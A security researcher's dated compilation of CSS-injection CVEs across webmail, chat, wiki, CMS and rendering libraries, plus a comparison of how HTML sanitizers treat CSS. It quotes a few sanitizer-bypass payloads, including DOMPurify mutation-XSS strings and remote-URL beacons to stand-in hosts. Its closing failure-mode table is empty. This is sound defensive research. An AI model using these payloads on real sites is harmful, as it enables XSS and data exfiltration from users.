# C: CSS injection: product CVEs, sanitizer behaviour, CSP

Collected 2026-11-08. All facts below were read from public pages only. No traffic was sent to any target.

**Method.** I swept the GitHub Advisory DB query `css injection` (pages 1-6), plus `"style tag" sanitizer`. I ran NVD API keyword searches: `CSS injection` (58 hits), `Cascading Style Sheets (CSS) injection` (8), `style attribute sanitiz` (31), `remote content CSS` (22), `GitLab CSS` (1). I verified every CVE row against the cve.org record (`cveawg.mitre.org/api/cve/<id>`). Vendor advisories, GHSA pages and sanitizer source/README files at current HEAD were read directly.

**Legend.** "Date" = cve.org `datePublished` (GHSA-only rows use the GHSA publish date). "Affected" and "Fix" are quoted from the advisory. **UNVERIFIED** = the claim is not confirmed by a primary source. **INFERRED** = my reading of source code, not tested and not reported by the vendor.

---

## Part 1: CVEs and advisories (71 CVEs + 1 GHSA-only ID in 65 rows; 2 rows have no ID: Proton Mail, HedgeDoc)

### 1A. Webmail and email rendering (the densest cluster)

| Product | ID | Date | Affected | Where CSS entered | What the CSS achieved | Fix | URL |
|---|---|---|---|---|---|---|---|
| Roundcube | CVE-2024-42010 | 2024-08-05 | ≤1.5.7, 1.6.x ≤1.6.7 | Email `<style>`. The `mod_css_styles` regex blocklist ran on a *stripped* copy of the CSS, but the *original* was rendered, so `@import` could be smuggled | `@import` of unfiltered remote CSS, which leaks mailbox data through known CSS-leak techniques (C:H, 7.5) | 1.5.8 / 1.6.8 | https://www.sonarsource.com/blog/government-emails-at-risk-critical-cross-site-scripting-vulnerability-in-roundcube-webmail/ · https://nvd.nist.gov/vuln/detail/CVE-2024-42010 |
| Roundcube | CVE-2025-68460 | 2025-12-18 | <1.5.12, 1.6 <1.6.12 | HTML style sanitizer (CWE-116) | Information disclosure, CVSS 7.5 (reporter credited as "somerandomdev" per secondary sources) | 1.5.12 / 1.6.12 | https://nvd.nist.gov/vuln/detail/CVE-2025-68460 |
| Roundcube | CVE-2026-26079 | 2026-02-11 | <1.5.13, 1.6 <1.6.13 | CSS in email; **comments were mishandled** by the filter | CSS injection, S:C, C:L (4.7). Reported by CERT Polska | 1.5.13 / 1.6.13 | https://github.com/advisories/GHSA-pw24-qgf8-7qm8 · https://roundcube.net/news/2026/02/08/security-updates-1.6.13-and-1.5.13 |
| Roundcube | CVE-2026-35542 | 2026-04-03 | <1.5.14, 1.6 <1.6.14 | **Legacy `background` attribute on `<BODY>`** | Bypassed remote-image blocking, giving a tracking / info-disclosure beacon | 1.5.14 / 1.6.14 | https://roundcube.net/news/2026/03/18/security-updates-1.7-rc5-1.6.14-1.5.14 |
| Roundcube | CVE-2026-35545 | 2026-04-03 | <1.5.15, 1.6 <1.6.15 | SVG `<animate attributeName=fill/filter/stroke>` | Bypassed remote-image blocking | 1.5.15 / 1.6.15 | https://cveawg.mitre.org/api/cve/CVE-2026-35545 |
| Roundcube | CVE-2026-48848 | 2026-05-25 | 1.6.x <1.6.16, 1.7.x <1.7.1 | SVG `<animate attributeName="style">`, which animates the style attribute past the sanitizer | Full CSS injection (7.2). Reported by wooseokdotkim | 1.6.16 / 1.7.1 | https://github.com/advisories/GHSA-p64r-9rcj-x33x · https://roundcube.net/news/2026/05/24/security-updates-1.6.16-and-1.7.1 |
| Roundcube | CVE-2026-48846 | 2026-05-25 | 1.6.x <1.6.16, 1.7.x <1.7.1 | **CSS `var()` fallback**, e.g. `background-image: var(--x, url(//evil/1.gif))` per secondary write-up | Bypassed remote-image blocking. Reported by Geame | 1.6.16 / 1.7.1 | https://cveawg.mitre.org/api/cve/CVE-2026-48846 · https://github.com/roundcube/roundcubemail/commit/852350486b88b35b8544e8a630fad89e99e2150a |
| Roundcube | CVE-2026-114728 | 2026-10-22 | <1.6.20, 1.7.x <1.7.5 | FuncIRI attributes. The `url(` detector listed only *some* escaped spellings, so `\000075rl(` and `u\72 l(` slipped through | Remote content loaded without consent | Fixed by resolving CSS escapes before matching, and also checking `to` / `from` / `by` | https://cveawg.mitre.org/api/cve/CVE-2026-114728 · https://github.com/roundcube/roundcubemail/commit/2f74267f0e13bed7182b1d2294cc4f3c5c46dcee |
| Zimbra ZCS (Classic UI) | CVE-2025-66376 | 2026-01-05 | 10.0 <10.0.18, 10.1 <10.1.13 | CSS `@import` directives in HTML email. The sanitizer *stripped* the `@import` fragments, and the leftover characters re-joined into `<svg onload>` (secondary analysis) | **Stored XSS** that read mail and 2FA codes. **CISA KEV, added 2026-03-18**; exploited by a Russian espionage group (news) | 10.0.18 / 10.1.13 | https://wiki.zimbra.com/wiki/Zimbra_Releases/10.1.13#Security_Fixes · https://thehackernews.com/2026/07/russian-espionage-group-exploited.html |
| SnappyMail | CVE-2024-45800 | 2024-09-16 | <2.38.0 | `cleanHtml()` CSS handling. A fix for Outlook-style `<style><!-- </style>` created an injection via comment handling (`<<!\-\-/style>`), plus mXSS via `<math><annotation-xml>` | mXSS, mostly neutered by the default CSP. Data leak through the image proxy (e.g. hitting `localhost`) | 2.38.0 (removes unsupported elements) | https://github.com/the-djmaze/snappymail/security/advisories/GHSA-2rq7-79vp-ffxm |
| Proton Mail (web) | no CVE (Sonar, 2023-09-04) | fixed 2022-06/07 | n/a | Post-DOMPurify step renamed `<svg>` to `<proton-svg>`. `<style>` inside SVG has element children, but in HTML it is rawtext, so `</style>` inside an attribute closed it on re-parse | XSS. A blob-URL UUID was leaked 3 chars at a time with CSS `cross-fade()` + attribute selectors, then used to satisfy `script-src blob:`. $750 | SVG support removed | https://www.sonarsource.com/blog/code-vulnerabilities-leak-emails-in-proton-mail/ |
| Tuta (Tutanota) | GHSA-24v3-254g-jv85 (no CVE) | 2025-12-19 | @tutao/tutanota-utils <314.251111.0 | Contact fields concatenated into a Mithril hyperscript *selector* (`][href=...][style=position:fixed;width:150vw;height:200vh`) | Full-screen invisible link overlay, so any click navigates to an attacker URL. CSP blocked script | 314.251111.0 | https://github.com/advisories/GHSA-24v3-254g-jv85 |
| Thunderbird | CVE-2026-0818 | 2026-01-28 | <147.0.1, <140.7.1 | Outer HTML email's CSS stayed active over an *inline-decrypted OpenPGP* section | With remote content allowed, CSS rules + fonts + animations extracted the decrypted plaintext | 147.0.1 / 140.7.1 | https://www.mozilla.org/security/advisories/mfsa2026-07/ |
| FreeScout (helpdesk) | CVE-2026-40497 | 2026-04-21 | <1.8.213 | Mailbox signature. `stripDangerousTags()` removed script/form/iframe/object but **not `<style>`**; CSP was `style-src * 'self' 'unsafe-inline'` | Attribute-selector exfil of agents' **CSRF token**, then agent→admin privilege escalation. Incomplete fix of GHSA-jqjf-f566-485j | 1.8.213 | https://github.com/freescout-help-desk/freescout/security/advisories/GHSA-fh99-wr77-pxq3 |
| Open edX | CVE-2026-42857 | 2026-05-11 | ≥sumac (per GHSA) | Discussion post leading into notification email. `clean_thread_html_body()` denylist omitted `<style>`; rendered with `\|safe` | Any enrolled student could do email-open tracking (IP), content spoofing and phishing | commit cddc25cd (ulmo) | https://github.com/openedx/openedx-platform/security/advisories/GHSA-4xv3-5j4x-q8g4 |
| Firefox (paste CSS sanitizer) | CVE-2019-17016 / CVE-2019-17022 | 2020-01-08 | Firefox <72, ESR <68.4 | Pasting `<style>` into rich-text editors. (1) `@namespace` rewritten wrongly; (2) `<` and `>` not escaped | (1) Exfiltration on some sites; (2) XSS when the editor later copies innerHTML to innerHTML | Firefox 72 / ESR 68.4 | https://www.mozilla.org/security/advisories/mfsa2020-01/ |

### 1B. Chat, social and collaboration

| Product | ID | Date | Affected | Where CSS entered | Achieved | Fix | URL |
|---|---|---|---|---|---|---|---|
| Rocket.Chat | CVE-2022-35251 (H1 #1401268) | 2022-09-23 | <v5 | Messages, through the looser `marked` markdown parser option | Persistent style injection over the whole chat window: blocks functionality and hijacks content. Disclosed 2022-09-22 | v5 | https://hackerone.com/reports/1401268 |
| Misskey (fediverse) | CVE-2025-46340 | 2025-05-05 | 12.0.0 to <2025.4.1 | URL preview. A non-http(s) URL is returned raw and not CSS-escaped into `background-image` | Arbitrary styles on the preview: fake error UI for credential phishing, plus de-anonymisation | 2025.4.1 | https://github.com/misskey-dev/misskey/security/advisories/GHSA-3p2w-xmv5-jm95 |
| Vikunja | CVE-2026-123529 | 2026-11-08 | <2.7.1 | Task description / comment, table-cell `data-background-color` | Full-viewport phishing overlay; **zero-click** outbound `background-image` beacons | 2.7.1 | https://github.com/advisories/GHSA-rvvf-8m26-2qwr |
| OpenProject | CVE-2026-44696 | 2026-06-26 | <17.4.0 | Markdown rich text used `Sanitize::Config::RELAXED[:css]` (allows almost any property) on figure/img/table/td | CSS injection by any user with write access to descriptions / comments / news | 17.4.0 | https://github.com/opf/openproject/security/advisories/GHSA-j9q2-49mp-hmq5 |
| Splunk Enterprise / Cloud | CVE-2026-20254 (SVD-2026-0604) | 2026-06-10 | Ent <10.2.4/10.0.7/9.4.12/9.3.13 | Classic dashboard inline `style` values were not fully checked by the "Trusted Domains" control | Low-privilege user makes a higher-privilege viewer's browser send data / credentials to an external host. Credit: stok | listed versions | https://advisory.splunk.com/advisories/SVD-2026-0604 |
| MISP | CVE-2026-112183 | 2026-10-19 | <2.5.48 | Remote (linked-server) tag *colour* written into an inline `style`. HTML-entity encoding was applied, but the value is still CSS | UI spoof / limited CSS-based disclosure from a malicious linked instance | 2.5.48 | https://github.com/advisories/GHSA-jj77-qm54-jjwq |

### 1C. Wikis, docs and notes

| Product | ID | Date | Affected | Where CSS entered | Achieved | Fix | URL |
|---|---|---|---|---|---|---|---|
| MediaWiki Extension:CSS | CVE-2024-47845 | 2024-10-05 | 1.39 <1.39.9, 1.41 <1.41.3, 1.42 <1.42.2 | Whole stylesheets run through `Sanitizer::checkCss`, which was built for *single style attributes*. `@import "https://…"` (string form) went undetected | Unsanitized external CSS: IP leak and token extraction. Hit Miraheze / MyWikis / WikiForge | Switched to `wikimedia/css-sanitizer` (TemplateStyles' library) + hooks | https://phabricator.wikimedia.org/T368594 |
| MediaWiki core | CVE-2011-0047 | 2011-02-04 | <1.16.2 | Crafted **CSS comments** | XSS ("CSS injection vulnerability"), IE-era `expression()` | 1.16.2 | https://cveawg.mitre.org/api/cve/CVE-2011-0047 |
| XWiki | CVE-2026-26000 | 2026-02-12 | <16.10.13, 17.0.0-rc-1 to <17.4.6, 17.5.0 to <17.9.0 | CSS in comments | Whole wiki turned into one link area: clickjacking to an untrusted site | Kept CSS (it is a feature). Added a confirmation dialog for external links | https://github.com/advisories/GHSA-74rh-c5rh-88vg |
| Joplin (Electron desktop) | CVE-2026-105784 | 2026-10-05 | <3.7.13 | `jsoncanvas` fence leads to the Markdown renderer, then `dangerouslySetInnerHTML` into the **main app document** | `<style>` + remote `@import` restyle trusted app chrome, signal note-open, leak attribute values. CSP stopped script, so impact stays CSS / UI redress | 3.7.13 | https://github.com/laurent22/joplin/security/advisories/GHSA-6h4j-86j4-x4q4 |
| HedgeDoc / CodiMD 1.x | no CVE, issue #587 | closed 2020-11-18 | 1.x | Arbitrary `<style>` in notes, originally treated as a feature (#136) | Page-wide restyle outside the note | **Won't-fix in 1.x**, deferred to the 2.0 rewrite. Still a candidate surface on 1.x instances | https://github.com/hedgedoc/hedgedoc/issues/587 |
| Grav CMS | CVE-2026-55890 · CVE-2026-58657 | 2026-07-10 · 2026-07-08 | <2.0.0-rc.9 · ≤2.0.0-rc.9 / 2.0 branch | Markdown image `?style=` reached `MediaObjectTrait::style()`. Then the `resize()` media action wrote values into `styleAttributes` (each one an incomplete fix of the previous) | Editor-to-admin stored CSS when the admin previews the page | 2.0.0-rc.9 / 2.0.0 | https://github.com/getgrav/grav/security/advisories/GHSA-pmf8-g7c8-7v54 · https://github.com/getgrav/grav/security/advisories/GHSA-ffmg-hfvg-jhg9 |
| Swagger UI | CVE-2019-17495 | 2019-10-10 | <3.23.11 | Remote spec JSON. `<style>@import` combined with **Relative Path Overwrite** | Input-value exfiltration, e.g. **CSRF token** | 3.23.11 | https://cveawg.mitre.org/api/cve/CVE-2019-17495 |
| M-Files Web | CVE-2026-18372 | 2026-08-19 | <26.8.16330.2 | Vault-admin custom CSS | CSS shown to other vault users | 26.8.16330.2 | https://empower.m-files.com/security-advisories/CVE-2026-18372 |

### 1D. Forums and CMS

| Product | ID | Date | Affected | Where CSS entered | Achieved | Fix | URL |
|---|---|---|---|---|---|---|---|
| phpBB | CVE-2019-16108 | 2020-03-19 | ≤3.2.7 | BBCode | Arbitrary CSS token sequence on the page (rated 7.5 by NVD) | 3.2.8 | https://github.com/advisories/GHSA-8hc2-hvrc-x4qr |
| Discourse (discourse-bbcode plugin) | CVE-2022-46162 | 2022-11-30 | before commit 91478f5 | BBCode rendering (the tag is not named in the advisory) | CSS injection. Workaround offered: keep CSP on | commit 91478f5 | https://github.com/discourse/discourse-bbcode/security/advisories/GHSA-8c87-xpqv-c7mp |
| Stackable (WordPress) | CVE-2024-8760 | 2024-10-12 | ≤3.13.6 | **Unauthenticated** comments carrying style info | Exfil of **admin nonces** usable for time-limited CSRF | >3.13.6 | https://cveawg.mitre.org/api/cve/CVE-2024-8760 |
| Snipe-IT | CVE-2026-86738 | 2026-09-08 | <8.7.0 | Custom CSS field. The sanitizer *reversed* HTML-encoding of `>` and `"` | Superuser plants `@import` + `url()` selectors and steals other superusers' **CSRF tokens**, leading to ATO | 8.7.0 | https://github.com/advisories/GHSA-hxfh-ccwg-qrc6 |
| ApostropheCMS color-field | CVE-2026-33889 | 2026-04-15 | ≤4.28.0 | Colour value starting `--` skipped TinyColor validation and was concatenated into `<style>` | **`</style>` breakout leading to stored XSS** for every visitor | commit 6a89bdb | https://github.com/apostrophecms/apostrophe/security/advisories/GHSA-97v6-998m-fp4g |
| Spring MVC JSP form tags | CVE-2026-41846 | 2026-06-09 | 7.0.0-7.0.7, 6.2.0-6.2.18, 6.1.0-6.1.27, 5.3.0-5.3.48 | User values in `cssClass` / `cssErrorClass` / `cssStyle` | HTML/JS injection (XSS) | per Spring advisory | https://spring.io/security/cve-2026-41846 |

### 1E. Diagram, markdown and rendering libraries (high reuse, so findings repeat downstream)

| Product | ID | Date | Affected | Where CSS entered | Achieved | Fix | URL |
|---|---|---|---|---|---|---|---|
| Mermaid | CVE-2022-31108 | 2022-06-28 (GHSA) | ≥8.0.0 <9.1.2 | `textColor` theme variable | Rules outside the graph. The advisory PoC exfiltrates `input[name=secret][value^=g]` via `background-image` | 9.1.2 | https://github.com/advisories/GHSA-x3vm-38hw-55wf |
| Mermaid | CVE-2026-41159 | 2026-05-29 | 11.0.0-alpha.1 to ≤11.14.0; ≤10.9.5 | `fontFamily`, `themeCSS`, `altFontFamily`. The stylis `&` scope was escaped with **`:not(&)`** | Page defacement; DOM-attribute exfil via `:has()` | 11.15.0 / 10.9.6, or `securityLevel: "sandbox"` | https://github.com/advisories/GHSA-87f9-hvmw-gh4p |
| Mermaid | CVE-2026-41148 | 2026-05-22 | ≤10.9.5; 11.0.0-alpha.1 to 11.12.0 per CVE text (GHSA says up to 11.14.0) | State-diagram `classDef`. An unrestricted regex led to `style.innerHTML`, and a `}` closes the selector | Defacement, `url()` tracking, `:has()` exfil | 11.15.0 / 10.9.6 | https://github.com/advisories/GHSA-xcj9-5m2h-648r |
| Mermaid | CVE-2026-50159 | 2026-08-06 | <11.16.1; <10.9.8 | Diagram class/id names. The namespacing middleware allowed **sibling combinators** `+` and `~` | Styles applied to DOM *next to* the SVG: UI redress, conditional probing | 11.16.1 / 10.9.8 | https://github.com/advisories/GHSA-6x64-9x62-f2gx |
| JetBrains YouTrack (Mermaid consumer) | CVE-2026-59791 · CVE-2026-123850 | 2026-07-10 · 2026-11-06 | <2026.2.17012 · <2026.2.19422 | Mermaid rendering, then Mermaid config directives | CSS injection (Low) | listed builds | https://www.jetbrains.com/privacy-security/issues-fixed/ |
| Mistune (Python md) | CVE-2026-44899 · CVE-2026-115351 | 2026-05-26 · 2026-10-22 | <3.2.1 · 3.2.1 to <3.3.0 | Image directive `:width:`/`:height:` checked with a **prefix-only regex** `^\d+(?:\.\d*)?`. Then figure `figwidth` was not validated at all | Arbitrary declarations in `style=`, including `background:url()` beacons that leak attribute values | 3.2.1 · 3.3.0 | https://github.com/lepture/mistune/security/advisories/GHSA-ccfx-mfmx-2fx9 · https://github.com/lepture/mistune/security/advisories/GHSA-xmwc-wjpr-q378 |
| Chartkick (Ruby) | CVE-2020-16254 | 2020-08-05 | ≤3.3.2 | `width` / `height` options. `html_escape` does not stop `;` | Extra properties such as `background-image:url()` | 3.4.0 (alphanumerics and `%` only) | https://github.com/ankane/chartkick/issues/546 |
| Go `html/template` | CVE-2023-24539 | 2023-05-11 | Go stdlib (see Go advisory) | `<` and `>` were not treated as dangerous in **CSS contexts**; templates with actions split by `/` could close the CSS context early | HTML injection out of a CSS context | Go point release | https://cveawg.mitre.org/api/cve/CVE-2023-24539 |
| Astro View Transitions | CVE-2026-114127 | 2026-10-21 | 7.1.0 to <7.3.3 | Animation props (duration / easing / name…). Delimiters escape the declaration (`<` is still escaped) | Hide or reposition content, generated text, conditional loads that leak DOM attributes | 7.3.3 | https://github.com/withastro/astro/security/advisories/GHSA-mpr7-6m5w-76rw |
| Hono JSX SSR | CVE-2026-44458 | 2026-05-13 | <4.12.18 | Style-object value or property name was escaped for HTML, **not for CSS** | Extra declarations (no JS, no attribute breakout) | 4.12.18 | https://github.com/honojs/hono/security/advisories/GHSA-qp7p-654g-cw7p |
| WeasyPrint (HTML to PDF) | CVE-2026-49452 | 2026-08-18 | <69.0 | **Presentational-hint `background` attribute** put into `background-image:url()` | CSS injection + **server-side requests (SSRF)** through `url()` | 69.0 | https://github.com/advisories/GHSA-jhhc-3hcp-qhm5 |
| SAPUI5 `sap.m.FormattedText` | CVE-2023-30743 | 2023-05-09 | SAP_UI 750/754-757, UI_700 200 | FormattedText control | Blocks interaction; phishing if URLs are not validated | SAP patch | https://cveawg.mitre.org/api/cve/CVE-2023-30743 |
| tarteaucitron.js | CVE-2025-31138 | 2025-04-07 | <1.20.1 | width/height values (`100%;height:100%;position:fixed;`) | Viewport overlay / clickjacking (needs a high-privilege author) | 1.20.1 | https://github.com/AmauriC/tarteaucitron.js/security/advisories/GHSA-7524-3396-fqv3 |
| SpecifyJS | CVE-2026-50290 | 2026-08-21 | <0.2.136 | Regex stripping of `expression(` / `url(javascript:` bypassed by `\65xpression(`, NUL bytes, `exp/**/ression(` | IE6-10 only. A textbook example of **regex vs CSS escapes and comments** | 0.2.136 (normalises escapes, strips comments first) | https://cveawg.mitre.org/api/cve/CVE-2026-50290 |

### 1F. HTML / CSS sanitizer libraries (style-related)

| Library | ID | Date | Affected | Trigger config | What happened | Fix | URL |
|---|---|---|---|---|---|---|---|
| DOMPurify | CVE-2019-16728 | 2019-09-24 | <2.0.1 | default | mXSS: `<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">`. `<style>` is rawtext in HTML but has element children in SVG; `</p>` moved content out of `<svg>` on re-parse | 2.0.1 | https://web.archive.org/web/2021/https://research.securitum.com/dompurify-bypass-using-mxss/ |
| DOMPurify | CVE-2020-26870 | 2020-10-07 | <2.0.17 | default | Namespace confusion: `<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>`. `<style>` under `mglyph` is MathML (parsed); after re-parse it is HTML (rawtext), or the reverse | 2.0.17 | https://web.archive.org/web/2021/https://research.securitum.com/mutation-xss-via-mathml-mutation-dompurify-2-0-17-bypass/ |
| Bleach | CVE-2021-23980 | 2023-02-16 | (see GHSA) | svg/math + p/br + a rawtext tag (style, title, noscript…) + `strip_comments=False` | mXSS (none of these tags are default) | 3.3.0 per GHSA (UNVERIFIED version) | https://github.com/mozilla/bleach/security/advisories/GHSA-vv2x-vrpj-qqpq |
| sanitize-html | CVE-2024-21501 | 2024-02-24 | <2.12.1 | `style` attribute allowed, backend use | postcss resolves `/*# sourceMappingURL=… */` inside the style value. Whether the style is stripped or kept reveals **server file existence** (file enumeration) | 2.12.1 | https://gist.github.com/Slonser/8b4d061abe6ee1b2e10c7242987674cf |
| OWASP Java HTML Sanitizer | CVE-2021-42575 | 2021-10-18 | <20211018.1 | policies allowing SELECT / STYLE / OPTION | Policy not enforced, leading to XSS | 20211018.1 | https://cveawg.mitre.org/api/cve/CVE-2021-42575 |
| OWASP Java HTML Sanitizer | CVE-2025-66021 | 2025-11-26 | 20240325.1 | `noscript` + `style` with `allowTextIn("style")` | XSS: CSS not sanitized and disallowed tags pass. "No known patch" at publication | none at publication | https://github.com/OWASP/java-html-sanitizer/security/advisories/GHSA-g9gq-3pfx-2gw2 |
| Rails::Html::Sanitizer | CVE-2022-32209, CVE-2022-23520 | 2022-06-24, 2022-12-14 | <1.4.3, then <1.4.4 (incomplete fix) | allowed tags overridden to include **select + style** | XSS | 1.4.4 | https://github.com/advisories/GHSA-pg8v-g4xq-hww9 · https://github.com/advisories/GHSA-rrfc-7g8p-99q8 |
| Rails::Html::Sanitizer | CVE-2022-23519 | 2022-12-14 | <1.4.4 | **math+style** or **svg+style** | XSS | 1.4.4 | https://github.com/advisories/GHSA-9h9g-93gc-623h |
| Rails::HTML::Sanitizer (HTML5 mode) | CVE-2024-53985 · 53986 · 53987 · 53988 · 53989 | 2024-12-02 | 1.6.0 with Rails ≥7.1.0 | math/svg+style; style without svg/math; math+mtext+table+style+mglyph/malignmark; noscript | XSS | 1.6.1 | https://github.com/rails/rails-html-sanitizer/security/advisories/GHSA-w8gc-x259-rc7x |
| HtmlSanitizer (.NET, mganss) | CVE-2020-26293 | 2021-01-04 | <5.0.372 | `<style>` explicitly allowed (it is **not** allowed by default) | Script injected through the sanitizer | 5.0.372 | https://github.com/advisories/GHSA-8j9v-h2vp-2hhv |
| HtmlSanitizer (.NET) | CVE-2023-44390 | 2023-10-05 | <8.0.723 | `svg` or `math` allowed | Foreign-content bypass to arbitrary HTML/JS | 8.0.723 / 8.1.722-beta | https://github.com/mganss/HtmlSanitizer/security/advisories/GHSA-43cp-6p3q-2pc4 |
| TYPO3 html-sanitizer | CVE-2026-47344 | 2026-06-08 | <2.3.2 | `ALLOW_INSECURE_RAW_TEXT` | `</style\t>` (whitespace-variant end tag) is accepted by browsers but missed by the sanitizer, so content escapes | 2.3.2 | https://typo3.org/security/advisory/typo3-core-sa-2026-006 |
| html_sanitize_ex (Elixir) | CVE-2026-68747 | 2026-08-06 | 0.3.1 to <1.4.5; 1.5.0-rc.0 to <1.5.4 | CSS scrubber applied its allowlist through `Regex.replace` over `prop: value` matches. **Anything that did not match passed untouched**, so `@import url(//attacker/…)` survived while the same URL in `background:` was removed | Remote stylesheet import (no `<style>` escape, no script) | 1.4.5 / 1.5.4 | https://github.com/rrrene/html_sanitize_ex/security/advisories/GHSA-87v2-pfhj-r5x7 |
| rhukster/dom-sanitizer (PHP) | CVE-2026-40301 | 2026-04-17 | <1.0.10 | **SVG `<style>`** allowed, text never inspected | `url()` / `@import` to an attacker host | 1.0.10 | https://github.com/rhukster/dom-sanitizer/security/advisories/GHSA-93vf-569f-22cq |
| darylldoyle svg-sanitizer (PHP) | CVE-2026-117539 | 2026-10-27 | <1.0.0 | SVG upload: style content, **unquoted `url()`**, image href | Embedding external resources: page-data exfil, tracking, IP leak | 1.0.0 | https://github.com/advisories/GHSA-crrh-v25v-h623 |

**Not found (recorded so they are not re-searched).** I found no CSS-injection CVE or GHSA for GitLab (NVD "GitLab CSS" returns one unrelated hit), Gitea/Forgejo, Grafana, Mattermost, Zulip, Element/Matrix, Nextcloud Mail, Horde, NodeBB, Flarum, MyBB, Confluence, Obsidian, Notion, KaTeX, MathJax, PlantUML or markdown-it.

- Grafana CVE-2018-18624 "XSS via a column style" is a table-panel config field, not CSS. It is a false friend for keyword searches.
- **Electron.** No verified case where CSS alone reached RCE. In Electron the CSS lands in the app's own chrome (Joplin, above), and CSPs there usually leave style open. Electron XSS-to-RCE cases (DbGate GHSA-35xm-qvjg-8m42, SiYuan GHSA-phhp-9rm9-6gr2) are script injection, not CSS.

---

## Part 2: How sanitizers treat CSS (from current source and docs)

| Sanitizer (version read) | `<style>` element by default | `style` attribute by default | Does it inspect CSS content? | How to remove style | Source |
|---|---|---|---|---|---|
| **DOMPurify 3.4.17** (npm latest, 2026-11-08) | **Allowed**: in the HTML tag list (`src/tags.ts`) and the SVG tag list | **Allowed**: in the HTML and SVG attribute lists (`src/attrs.ts`) | **No CSS parser.** The README says it "per default allows CSS". `purify.ts` has no `url(` / `@import` handling. The only style-specific logic is (a) under `SAFE_FOR_XML`, dropping attribute values that contain raw-text closers like `</style`, and (b) a "style-with-element-child" kill rule for DOM-node input (3.4.14+) | `FORBID_TAGS:['style']`, `FORBID_ATTR:['style']` (README examples), or a tight `ALLOWED_TAGS`/`ALLOWED_ATTR`, or an `uponSanitizeAttribute` hook for custom CSS filtering | https://github.com/cure53/DOMPurify/blob/main/README.md · https://github.com/cure53/DOMPurify/blob/main/src/tags.ts · https://github.com/cure53/DOMPurify/blob/main/src/attrs.ts |
| **sanitize-html 2.18.1** (now in the apostrophe monorepo) | Not in default `allowedTags`. It is in `nonTextTags`, so its **content is discarded** when the tag is disallowed. Allowing it logs a warning ("Allowing either `script` or `style` leaves you open to XSS") unless `allowVulnerableTags:true` | Not in default `allowedAttributes` (only `a` and `img` attributes) | If `style` is allowed: postcss parses it (`parseStyleAttributes` defaults to true). **If `allowedStyles` is unset, `filterCss()` returns the AST unchanged, so every declaration passes.** With `allowedStyles`: regex per property. README: "URLs in inline styles are NOT filtered by any mechanism other than your regular expression" and "don't forget `^` and `$`" | Do not allow it, or use anchored `allowedStyles` regexes | https://github.com/apostrophecms/apostrophe/blob/main/packages/sanitize-html/README.md · `index.js` `filterCss()` |
| **Bleach** (README: **unmaintained since 2026-06-05**, no further security fixes) | Not default | If `style` is allowed with no `css_sanitizer`: `NoCssSanitizerWarning` and the **value is set to ""** | `CSSSanitizer` parses with tinycss2 and keeps a declaration **if its property name is in the allowlist. Values are never inspected.** The default allowlist includes `cursor` (accepts `url()`), so `cursor:url(//x),auto` would pass. **INFERRED** from source. `sanitize_css` is applied to style *attributes* (`sanitizer.py`), not `<style>` text. At-rules and parse errors are silently dropped | Do not allow `style`, or pass a tighter `CSSSanitizer(allowed_css_properties=…)` | https://github.com/mozilla/bleach/blob/main/bleach/css_sanitizer.py · https://github.com/mozilla/bleach/blob/main/bleach/sanitizer.py · https://github.com/mozilla/bleach/blob/main/README.rst |
| **HTML Purifier** (master) | Not part of the allowed set. The optional `Filter.ExtractStyleBlocks` (default false) removes `<style>` blocks, cleans them with CSSTidy and hands them back separately | Validated per property by `CSSDefinition`, each with a typed value validator. `background-image` and `list-style-image` accept `url()` that goes through the URI filters, so **external images are allowed unless `URI.DisableExternalResources`**. "Tricky" props (display, visibility, overflow…) need `CSS.AllowTricky`; `position` / `z-index` need `CSS.Trusted`; `!important` is stripped unless `CSS.AllowImportant` | Yes, property **and** value grammar | `CSS.AllowedProperties` (subtractive) | https://github.com/ezyang/htmlpurifier/blob/master/library/HTMLPurifier/CSSDefinition.php · `ConfigSchema/schema/CSS.*.txt` |
| HTML Purifier, legacy attributes | n/a | n/a | `AttrTransform_Background` turns `background="X"` into `background-image:url(X)` (the code comment says "some validation should happen here"). `bgcolor` maps to a Color definition | n/a | https://github.com/ezyang/htmlpurifier/blob/master/library/HTMLPurifier/AttrTransform/Background.php |
| **OWASP Java HTML Sanitizer** | Only if the policy allows it. `allowTextIn("style")` is the CVE-2021-42575 / CVE-2025-66021 trap | Only via `allowStyling()` (`CssSchema.DEFAULT`) | Property allowlist **with per-property value grammar**. The `url(...)` bit is opt-in ("CSS URLs are fetched without user interaction"), and the default attribute policy **drops every `url()`**. `position` / `transform` are withheld from DEFAULT | Do not call `allowStyling()` | https://github.com/OWASP/java-html-sanitizer/blob/master/owasp-java-html-sanitizer/src/main/java/org/owasp/html/CssSchema.java |
| **Loofah / Rails::Html::Sanitizer** | Not allowed in Rails SafeList by default. Every Rails CVE above requires the developer to add `style` | Through Loofah `scrub_css` | Crass parse. **Drops any property containing a `url` / `bad_url` / `bad_string` token.** Property, function and keyword allowlists. Re-parses the rebuilt declaration and keeps it only if it round-trips identically (defends against token-joining) | n/a | https://github.com/flavorjones/loofah/blob/main/lib/loofah/html5/scrub.rb |
| **Google Caja** (historical) | HTML + CSS sanitizer. **Archived 2021-01-31**; users told to move to Closure's sanitizers | Jupyter Notebook (2.x+) used Caja to sanitize Markdown cells, stripping all JS **and CSS** | Value-aware | n/a | https://github.com/googlearchive/caja · https://jupyter-notebook.readthedocs.io/en/4.x/security.html |
| **JupyterLab** (Caja lists ported onto sanitize-html) | `style` attribute globally allowed; `allowedStyles` regex for each property | n/a | Per-property regexes, but `url: url\(.*?\)` is accepted inside `background`, `background-image` and `cursor`, so **any remote URL is allowed** in sanitized output (remote loads then depend on CSP). INFERRED from source | n/a | https://github.com/jupyterlab/jupyterlab/blob/main/packages/apputils/src/sanitizer.ts |
| **HTML Sanitizer API** (`Element.setHTML`, now in WHATWG HTML) | **Not allowed** in the default config, for HTML `<style>` and SVG `<style>` | **Not in** the default allowed attributes | MDN documents no CSS-content filtering. "Safe" methods always strip **XSS-unsafe** items even under a custom config, but `style` is not on the XSS-unsafe baseline, so a custom config can re-enable it and the CSS goes through unchecked (INFERRED). Support: "Limited availability" | Default config already removes it | https://developer.mozilla.org/en-US/docs/Web/API/HTML_Sanitizer_API/Default_sanitizer_configuration · https://developer.mozilla.org/en-US/docs/Web/API/HTML_Sanitizer_API |

### Common failure modes, with real examples

| Failure mode | Mechanism | Real cases |
|---|---|---|
